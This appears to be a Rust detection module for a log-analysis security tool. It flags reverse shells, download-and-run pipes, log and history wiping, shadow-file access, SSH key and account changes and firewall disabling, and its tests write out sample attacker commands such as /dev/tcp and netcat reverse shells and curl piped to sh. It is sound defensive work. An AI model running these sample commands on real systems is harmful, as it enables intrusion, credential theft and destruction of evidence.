// suspicious command lines, from sudo, cron, auditd and anything that logs what it runs

use std::collections::BTreeMap;

use super::command_line::{SHELLS, Step, program, steps};
use super::finding::{Finding, Rule};
use crate::core::telemetry_event::{EventType, Severity, TelemetryEvent};

struct Pattern {
    rule: Rule,
    what: &'static str,
    signs: &'static [Sign],
}

// auditd shows every program, and most of them only look at the files these rules are about. so it matters
// which one is started, not only what stands in the line
enum Sign {
    // the line has all of these parts, in small or capital letters
    Says(&'static [&'static str]),
    // one of these programs is started and told all of these parts
    Runs(&'static [&'static str], &'static [&'static str]),
    // the same, but the parts are anywhere in the line, in small or capital letters
    RunsAndSays(&'static [&'static str], &'static [&'static str]),
    // what one of these programs puts out is run by a shell
    FeedsShell(&'static [&'static str], &'static [&'static str]),
    // a program gets to see what is in this file
    Reads(&'static str),
    // a program that can change this file is told to open it
    Changes(&'static str),
    // this file is deleted, or nothing is left in it
    Wipes(&'static str),
}
use Sign::{Changes, FeedsShell, Reads, Runs, RunsAndSays, Says, Wipes};

const fn rule(
    name: &'static str,
    severity: Severity,
    tactic: &'static str,
    technique: &'static str,
    recommendation: &'static str,
) -> Rule {
    Rule { name, severity, tactic, technique, recommendation }
}

const PATTERNS: &[Pattern] = &[
    Pattern {
        rule: rule(
            "reverse_shell",
            Severity::Critical,
            "execution",
            "T1059.004",
            "isolate the host now and look for the remote end of the connection",
        ),
        what: "reverse shell",
        signs: &[
            Says(&["/dev/tcp/"]),
            Runs(&["nc", "ncat", "netcat"], &[" -e "]),
            RunsAndSays(&["socat"], &["exec:"]),
            RunsAndSays(&["mkfifo"], &["nc "]),
            RunsAndSays(&["python", "python2", "python3"], &["socket", "subprocess"]),
            RunsAndSays(&["perl"], &["socket", "exec"]),
        ],
    },
    Pattern {
        rule: rule(
            "download_and_run",
            Severity::High,
            "command and control",
            "T1105",
            "fetch a copy of the downloaded script for analysis and check what it changed",
        ),
        what: "download piped into a shell",
        signs: &[
            FeedsShell(&["curl", "wget"], &[]),
            FeedsShell(&["base64"], &[" -d"]),
            FeedsShell(&["base64"], &[" -D"]),
            FeedsShell(&["base64"], &["--decode"]),
        ],
    },
    Pattern {
        rule: rule(
            "powershell_download",
            Severity::High,
            "execution",
            "T1059.001",
            "collect the script block logs and check for follow up activity on the host",
        ),
        what: "powershell download and run",
        signs: &[
            Says(&["downloadstring"]),
            Says(&["iex", "net.webclient"]),
            Says(&["iex", "invoke-webrequest"]),
            Says(&["powershell", "-encodedcommand"]),
            Says(&["powershell", " -enc "]),
        ],
    },
    Pattern {
        rule: rule(
            "log_tampering",
            Severity::Critical,
            "defense impairment",
            "T1685.006",
            "preserve the remaining logs off the host before doing anything else",
        ),
        what: "log removal",
        signs: &[
            Wipes("/var/log"),
            Runs(&["journalctl"], &["--vacuum"]),
            Says(&["wevtutil", " cl "]),
        ],
    },
    Pattern {
        rule: rule(
            "history_tampering",
            Severity::High,
            "stealth",
            "T1070.003",
            "compare with audit logs for the commands that were hidden",
        ),
        what: "shell history removal",
        signs: &[
            Wipes("_history"),
            Runs(&["history"], &[" -c"]),
            Says(&["unset histfile"]),
            Says(&["histsize=0"]),
        ],
    },
    Pattern {
        rule: rule(
            "credential_file_access",
            Severity::High,
            "credential access",
            "T1003.008",
            "rotate the passwords of every local account on the host",
        ),
        what: "password hash access",
        signs: &[Reads("/etc/shadow"), Runs(&["unshadow"], &[])],
    },
    Pattern {
        rule: rule(
            "ssh_key_added",
            Severity::High,
            "persistence",
            "T1098.004",
            "review authorized_keys for keys nobody recognizes",
        ),
        what: "change to authorized ssh keys",
        signs: &[Changes("authorized_keys")],
    },
    Pattern {
        rule: rule(
            "account_created",
            Severity::Medium,
            "persistence",
            "T1136.001",
            "confirm the new account was requested, remove it otherwise",
        ),
        what: "new local account",
        signs: &[
            Runs(&["useradd", "adduser"], &[]),
            Says(&["net user ", " /add"]),
            Says(&["new user: name="]),
        ],
    },
    Pattern {
        rule: rule(
            "admin_group_changed",
            Severity::High,
            "persistence",
            "T1098",
            "confirm the group change was requested, revert it otherwise",
        ),
        what: "account added to an admin group",
        signs: &[
            Says(&["localgroup administrators", "/add"]),
            Runs(&["usermod"], &["sudo"]),
            Runs(&["usermod"], &["wheel"]),
            Runs(&["gpasswd"], &[" -a", "sudo"]),
            Runs(&["gpasswd"], &[" -a", "wheel"]),
        ],
    },
    Pattern {
        rule: rule(
            "cron_changed",
            Severity::Medium,
            "persistence",
            "T1053.003",
            "review the crontab for jobs nobody recognizes",
        ),
        what: "scheduled job change",
        signs: &[Runs(&["crontab"], &[]), Changes("/etc/cron")],
    },
    Pattern {
        rule: rule(
            "firewall_disabled",
            Severity::High,
            "defense impairment",
            "T1686",
            "turn the firewall back on and check what connected in the meantime",
        ),
        what: "firewall switched off",
        signs: &[
            Runs(&["ufw"], &[" disable"]),
            Runs(&["iptables", "ip6tables"], &[" -F"]),
            Runs(&["systemctl"], &[" stop firewalld"]),
            Runs(&["setenforce"], &[" 0"]),
        ],
    },
];

// they say something about a file, but not what is in it. "(" stands for a script in brackets, which has steps
// of its own, and "for" only names files
const LOOK: &[&str] = &[
    "(",
    "[",
    "[[",
    "basename",
    "cmp",
    "command",
    "dirname",
    "dpkg",
    "du",
    "echo",
    "file",
    "for",
    "logger",
    "ls",
    "man",
    "md5sum",
    "printf",
    "readlink",
    "realpath",
    "rpm",
    "run-parts",
    "sha1sum",
    "sha256sum",
    "sha512sum",
    "stat",
    "test",
    "wc",
    "which",
];
// they show what is in it and leave it as it is
const READ: &[&str] = &[
    "awk", "cat", "cut", "diff", "egrep", "fgrep", "find", "grep", "head", "less", "more", "sort",
    "strings", "tail", "view", "zcat", "zgrep",
];

fn has(text: &str, parts: &[&str]) -> bool {
    parts.iter().all(|part| text.contains(part))
}

impl Sign {
    fn is_in(&self, steps: &[Step], lower: &str) -> bool {
        match self {
            Says(parts) => has(lower, parts),
            Runs(programs, parts) => {
                steps.iter().any(|s| programs.contains(&s.program) && has(s.context, parts))
            }
            RunsAndSays(programs, parts) => {
                has(lower, parts) && steps.iter().any(|s| programs.contains(&s.program))
            }
            FeedsShell(programs, parts) => {
                let mut comes_from_there = false;
                steps.iter().any(|s| {
                    comes_from_there &= s.is_fed;
                    let is_run = comes_from_there && SHELLS.contains(&s.program);
                    comes_from_there |= programs.contains(&s.program) && has(s.command, parts);
                    is_run
                })
            }
            Reads(file) => steps
                .iter()
                .any(|s| writes(s, file) || names(s, file) && !LOOK.contains(&s.program)),
            Changes(file) => {
                steps.iter().any(|s| writes(s, file) || names(s, file) && !leaves_alone(s, file))
            }
            Wipes(file) => steps.iter().any(|s| wipes(s, file)),
        }
    }

    // a message can mention a command without saying where it begins
    fn is_mentioned(&self, text: &str, lower: &str) -> bool {
        let runs = |programs: &[&str]| {
            text.split_whitespace().any(|word| programs.contains(&program(word)))
        };
        match self {
            Says(parts) => has(lower, parts),
            Runs(programs, parts) => has(text, parts) && runs(programs),
            RunsAndSays(programs, parts) => has(lower, parts) && runs(programs),
            FeedsShell(programs, parts) => {
                let mut fed = text.split('|').skip(1).map(|next| program(next.trim_start()));
                has(text, parts) && runs(programs) && fed.any(|name| SHELLS.contains(&name))
            }
            Reads(file) | Changes(file) => text.contains(file),
            Wipes(file) => text.contains(file) && runs(&["rm", "shred", "truncate"]),
        }
    }
}

fn names(step: &Step, file: &str) -> bool {
    step.arguments().any(|word| word.contains(file))
}

// "echo x >> /etc/crontab"
fn writes(step: &Step, file: &str) -> bool {
    let mut targets = step.command.split('>').skip(1).filter_map(|t| t.split_whitespace().next());
    targets.any(|target| target.contains(file))
}

fn leaves_alone(step: &Step, file: &str) -> bool {
    match step.program {
        "ssh-keygen" => true,
        "sed" => !step.command.contains(" -i"),
        "tar" => step.arguments().next().is_some_and(|mode| !mode.contains('x')),
        // what is copied out of a folder is still in there
        "cp" | "install" | "rsync" | "scp" => {
            file.starts_with('/') && step.arguments().last().is_some_and(|to| !to.contains(file))
        }
        // a shell is given the name of a script. what it is told with -c has steps of its own
        name => [LOOK, READ, SHELLS].iter().any(|programs| programs.contains(&name)),
    }
}

fn wipes(step: &Step, file: &str) -> bool {
    let has = |part: &str| step.context.contains(part);
    let is_aimed = match step.program {
        "rm" | "shred" | "truncate" | "unlink" => true,
        "find" => has(" -delete"),
        "sed" => has(" -i"),
        "cat" | "cp" | "ln" => {
            step.arguments().find(|word| !word.starts_with('-')) == Some("/dev/null")
        }
        _ => puts_nothing_in_it(step.command),
    };
    // "find /var/log/app -name *.gz" and "-mtime +30" only take what is old
    let is_cleaning_up = has("time +")
        || has("min +")
        || step.arguments().any(|word| word.starts_with('*') && is_old_log(word));
    is_aimed && !is_cleaning_up && step.arguments().any(|w| w.contains(file) && !is_old_log(w))
}

// "> /var/log/syslog", ": > /var/log/syslog" and "echo '' > /var/log/syslog"
fn puts_nothing_in_it(command: &str) -> bool {
    let Some((before, after)) = command.split_once('>') else { return false };
    let mut words = before.split_whitespace().map(|word| word.trim_matches(['"', '\'']));
    !after.starts_with('>')
        && words.all(|word| ["", ":", "true", "echo", "printf", "-n", "-e"].contains(&word))
}

// "pacct.29", "app-2026-03-01.log" and whatever was compressed. packages and admins clean them up. nobody has
// to do that with the logs that say who did what
fn is_old_log(path: &str) -> bool {
    let tells = ["auth.log", "secure", "wtmp", "btmp", "audit", "syslog", "messages"];
    let name = path.strip_suffix(".log").or(path.strip_suffix(".txt")).unwrap_or(path);
    let number = name.rsplit(['.', '-', '_']).next().filter(|number| number.len() < name.len());
    let is_packed = [".gz", ".xz", ".bz2", ".zst", ".old"].iter().any(|end| path.ends_with(end));
    let is_numbered =
        number.is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()));
    (is_packed || is_numbered) && !tells.iter().any(|log| path.contains(log))
}

// shows something instead of changing it, or is what a package does every day
fn is_routine(step: &Step) -> bool {
    let told: Vec<&str> = step.arguments().collect();
    match (step.program, &told[..]) {
        ("crontab", told) => told.contains(&"-l"),
        ("useradd", ["-D"]) => true,
        // debian keeps a copy of the password files, made at night when they changed
        ("cp", ["-p", "/etc/shadow", "shadow.bak"]) => true,
        // a firewall empties single chains of its own when it starts
        ("iptables" | "ip6tables", told) => {
            !matches!(told, ["-F"] | ["-F", "INPUT"] | ["-w", "-F"] | ["-w", "-F", "INPUT"])
        }
        ("journalctl", told) => told.iter().any(|word| keeps_some(word)),
        _ => false,
    }
}

// "--vacuum-time=30d" and "--vacuum-size=500M"
fn keeps_some(option: &str) -> bool {
    let Some((_, limit)) = option.split_once("--vacuum-").and_then(|(_, o)| o.split_once('='))
    else {
        return false;
    };
    let unit = limit.trim_start_matches(|c: char| c.is_ascii_digit());
    let is_long = |number: u32| match unit.chars().next() {
        Some('d' | 'w' | 'y' | 'G') => number > 0,
        Some('M') => number >= 50,
        _ => unit.starts_with("month"),
    };
    limit[..limit.len() - unit.len()].parse().is_ok_and(is_long)
}

// "adduser bob sudo" makes no account, it is debian's usermod
fn joins_a_group(step: &Step) -> bool {
    step.program == "adduser"
        && step.arguments().count() == 2
        && step.arguments().all(|word| !word.starts_with('-'))
}

// the numbers of the patterns that fit
fn patterns_in(event: &TelemetryEvent) -> Vec<usize> {
    let fitting = |fits: &dyn Fn(&Sign) -> bool| {
        (0..PATTERNS.len()).filter(|i| PATTERNS[*i].signs.iter().any(fits)).collect()
    };
    if let Some(command) = &event.command {
        let lower = command.to_ascii_lowercase();
        let mut steps = steps(event);
        steps.retain(|step| !is_routine(step));
        for step in steps.iter_mut().filter(|step| joins_a_group(step)) {
            step.program = "usermod";
        }
        return fitting(&|sign| sign.is_in(&steps, &lower));
    }
    // most messages are about something else: an http log that mentions /etc/shadow is a request
    let process = event.process_name.as_deref().unwrap_or_default().to_ascii_lowercase();
    let reports_commands = event.event_type == EventType::ProcessExecution
        || ["useradd", "usermod", "audit", "bash", "sh", "powershell", "powershell.exe"]
            .contains(&process.as_str());
    if !reports_commands {
        return Vec::new();
    }
    let lower = event.message.to_ascii_lowercase();
    fitting(&|sign| sign.is_mentioned(&event.message, &lower))
}

pub fn detect(events: &[&TelemetryEvent]) -> Vec<Finding> {
    let mut seen: BTreeMap<(usize, &str, &str), Vec<&TelemetryEvent>> = BTreeMap::new();
    for &event in events {
        for i in patterns_in(event) {
            let user = event.username.as_deref().unwrap_or("");
            seen.entry((i, &event.hostname, user)).or_default().push(event);
        }
    }
    seen.into_iter()
        .map(|((i, host, user), evidence)| {
            let pattern = &PATTERNS[i];
            let who = if user.is_empty() { String::new() } else { format!(" by {user}") };
            let text = evidence[0].command.as_deref().unwrap_or(&evidence[0].message);
            let shown: String = text.chars().take(200).collect();
            let title = format!("{} on {host}{who}", pattern.what);
            pattern.rule.finding(&[pattern.rule.name, host, user], title, shown, None, &evidence)
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use crate::engine::parse_lines;

    fn rules(lines: &[String]) -> Vec<String> {
        let events = parse_lines(lines.iter().map(String::as_str), "t");
        super::detect(&events.iter().collect::<Vec<_>>()).into_iter().map(|f| f.rule).collect()
    }

    fn sudo(command: &str) -> Vec<String> {
        rules(&[format!(
            "Mar 10 10:00:00 web sudo: eve : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND={command}"
        )])
    }

    fn cron(script: &str) -> Vec<String> {
        rules(&[format!("Mar 10 10:00:00 web CRON[7]: (root) CMD ({script})")])
    }

    // auditd has every argument on its own, here in hex. a script is one of them
    fn audit(command: &str) -> Vec<String> {
        let arguments: Vec<&str> = match command.split_once(" -c ") {
            Some((shell, script)) => shell.split(' ').chain(["-c", script]).collect(),
            None => command.split(' ').collect(),
        };
        let hex = |text: &str| text.bytes().map(|b| format!("{b:02X}")).collect::<String>();
        let shown: Vec<String> =
            arguments.iter().enumerate().map(|(i, a)| format!("a{i}={}", hex(a))).collect();
        let stamp = "msg=audit(1773136800.123:9):";
        rules(&[
            format!("type=SYSCALL {stamp} uid=0 auid=1000 comm=\"x\""),
            format!("type=EXECVE {stamp} argc={} {}", arguments.len(), shown.join(" ")),
        ])
    }

    #[test]
    fn flags_attacker_commands() {
        for (command, rule) in [
            ("/usr/bin/nc 6.6.6.6 4444 -e /bin/sh", "reverse_shell"),
            ("socat TCP:6.6.6.6:4444 EXEC:/bin/sh", "reverse_shell"),
            ("python3.11 -c import socket;import subprocess;s=socket.socket()", "reverse_shell"),
            ("/bin/rm -rf /var/log/auth.log", "log_tampering"),
            ("/bin/rm -f /var/log/auth.log.1", "log_tampering"),
            ("shred -u /var/log/wtmp", "log_tampering"),
            ("cp /dev/null /var/log/nginx/access.log", "log_tampering"),
            ("sed -i /6.6.6.6/d /var/log/nginx/access.log", "log_tampering"),
            ("find /var/log -type f -exec rm -f {} ;", "log_tampering"),
            ("find /var/log -type f -delete", "log_tampering"),
            ("journalctl --vacuum-time=1s", "log_tampering"),
            ("rm -f /root/.bash_history", "history_tampering"),
            ("ln -sf /dev/null /root/.bash_history", "history_tampering"),
            ("/bin/cat /etc/shadow", "credential_file_access"),
            ("cp /etc/shadow /tmp/s", "credential_file_access"),
            ("tee -a /home/eve/.ssh/authorized_keys", "ssh_key_added"),
            ("cp /tmp/authorized_keys /root/.ssh/", "ssh_key_added"),
            ("/usr/sbin/useradd -m helper", "account_created"),
            ("/usr/sbin/adduser --disabled-password helper", "account_created"),
            ("/usr/sbin/usermod -aG sudo helper", "admin_group_changed"),
            ("adduser helper sudo", "admin_group_changed"),
            ("gpasswd -a helper wheel", "admin_group_changed"),
            ("net localgroup administrators jdoe /add", "admin_group_changed"),
            ("crontab /tmp/jobs", "cron_changed"),
            ("cp /tmp/x /etc/cron.hourly/x", "cron_changed"),
            ("/usr/sbin/ufw disable", "firewall_disabled"),
            ("iptables -F", "firewall_disabled"),
        ] {
            assert_eq!(sudo(command), [rule], "{command}");
            assert_eq!(audit(command), [rule], "{command}");
            assert_eq!(audit(&format!("sudo -u root {command}")), [rule], "sudo {command}");
        }
    }

    #[test]
    fn flags_attacker_scripts() {
        for (script, rule) in [
            ("bash -i >& /dev/tcp/6.6.6.6/4444 0>&1", "reverse_shell"),
            ("mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc 6.6.6.6 4444 > /tmp/f", "reverse_shell"),
            ("curl http://6.6.6.6/x.sh | sh", "download_and_run"),
            ("cd /tmp && wget -qO- \"http://6.6.6.6/x?a=1&b=2\"|sudo bash", "download_and_run"),
            ("echo aWQ= | base64 -d | sh", "download_and_run"),
            ("> /var/log/auth.log", "log_tampering"),
            ("echo '' > /var/log/auth.log", "log_tampering"),
            ("cat /dev/null >/var/log/wtmp", "log_tampering"),
            ("for f in /var/log/*; do rm $f; done", "log_tampering"),
            ("find /var/log -type f | xargs rm -f", "log_tampering"),
            ("if [ -f /var/log/wtmp ]; then rm /var/log/wtmp; fi", "log_tampering"),
            ("cat</etc/shadow", "credential_file_access"),
            ("echo x::0:0::/:/bin/sh >> /etc/shadow", "credential_file_access"),
            ("echo ssh-rsa AAAA >> /root/.ssh/authorized_keys", "ssh_key_added"),
            ("cat key.pub >>authorized_keys", "ssh_key_added"),
            ("(crontab -l; echo \"* * * * * /tmp/x\") | crontab -", "cron_changed"),
            ("echo \"* * * * * root /tmp/x\" > /etc/cron.d/x", "cron_changed"),
        ] {
            assert_eq!(cron(script), [rule], "{script}");
            assert_eq!(sudo(&format!("/bin/sh -c {script}")), [rule], "{script}");
            assert_eq!(audit(&format!("sudo bash -c {script}")), [rule], "{script}");
        }
    }

    // where these rules looked for a word anywhere in the line, the logs of real servers had an attack in
    // them every day
    #[test]
    fn an_ordinary_day_is_no_finding() {
        for command in [
            "apt-get install -y adduser netcat-openbsd curl",
            "systemctl restart cron",
            "tail -f /var/log/syslog",
            "grep -r /var/log/nginx /etc/logrotate.d",
            "egrep -v ^(#|$) /etc/crontab",
            "cat /etc/crontab /etc/cron.d/certbot",
            "cp -a /etc/crontab /etc/cron.d /srv/backup/",
            "tar -czf /srv/backup/etc.tgz /etc/crontab /etc/cron.d",
            "crontab -u www-data -l",
            "ls -la /root/.ssh/authorized_keys /etc/shadow",
            "cat /home/bob/.ssh/authorized_keys",
            "ssh-keygen -lf /root/.ssh/authorized_keys",
            "usermod -aG docker bob",
            "adduser bob docker",
            "gpasswd -d bob sudo",
            "man useradd",
            "iptables -L -n",
            "ufw status",
            "docker run --rm -v /var/log:/var/log:ro alpine ls",
            "find / -name nc -o -name gitlab.rm -o -name .bash_history",
            "rm /var/log/nginx/access.log.12.gz /var/log/app/app-2026-03-01.log",
            "find /var/log/app -name *.log -mtime +30 -delete",
            "journalctl --vacuum-size=500M",
            // cron and the packages
            "/bin/sh /etc/cron.daily/logrotate",
            "/bin/sh -e /etc/cron.daily/apport",
            "run-parts --report /etc/cron.daily",
            "cmp -s shadow.bak /etc/shadow",
            "cp -p /etc/shadow shadow.bak",
            "rm -f -- /var/log/account//pacct.29 /var/log/account//pacct.29.gz",
            "useradd -D",
            "stat -Lc %n %a %u %U %g %G /etc/crontab",
            "stat -L /etc/shadow-",
            "/usr/bin/google_authorized_keys bob",
            "iptables -w -F DOCKER-USER",
            "iptables -t nat -F",
            // the compiler, when an x server starts
            "/usr/lib/gcc/x86_64-linux-gnu/11/cc1 -E -quiet -D EXT_SYNC -D X",
        ] {
            assert!(sudo(command).is_empty(), "{command}: {:?}", sudo(command));
            assert!(audit(command).is_empty(), "{command}: {:?}", audit(command));
            let with_sudo = audit(&format!("sudo {command}"));
            assert!(with_sudo.is_empty(), "sudo {command}: {with_sudo:?}");
        }
        for script in [
            "cd / && run-parts --report /etc/cron.hourly",
            "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )",
            "[ -x /etc/cron.daily/x ] && /etc/cron.daily/x --crond",
            "if [ ! -d /run/systemd/system ]; then /etc/cron.daily/x; fi",
            "/srv/backup.sh > /var/log/backup.log 2>&1; rm -f /tmp/lock",
            "/srv/backup.sh &> /var/log/backup.log",
            "echo \"$(date)\" > /var/log/last-run.log",
            "(date; uptime) >> /var/log/load.log",
            "curl -fsS \"https://example.org/list?a=1&b=2\" | sort | sha256sum",
            "find /var/log/app -name \"*.gz\" -exec rm {} \\;",
            "for f in /etc/cron.d/*; do cat $f; done",
        ] {
            assert!(cron(script).is_empty(), "{script}: {:?}", cron(script));
            let started = audit(&format!("/bin/sh -c {script}"));
            assert!(started.is_empty(), "{script}: {started:?}");
        }
    }

    #[test]
    fn a_web_request_is_not_a_command() {
        let line = "Mar 10 10:00:00 web nginx[1]: GET /../../etc/shadow 404".to_string();
        assert!(rules(&[line]).is_empty());
    }

    #[test]
    fn a_shell_that_logs_what_it_runs_is_read_too() {
        let line = |command: &str| {
            vec![format!("Mar 10 10:00:00 web bash[7]: HISTORY: PID=7 UID=0 {command}")]
        };
        assert_eq!(rules(&line("rm -rf /var/log/nginx")), ["log_tampering"]);
        assert_eq!(rules(&line("useradd helper")), ["account_created"]);
        assert_eq!(rules(&line("curl http://6.6.6.6/x | bash")), ["download_and_run"]);
        assert!(rules(&line("docker run --rm -v /var/log:/logs x")).is_empty());
    }
}
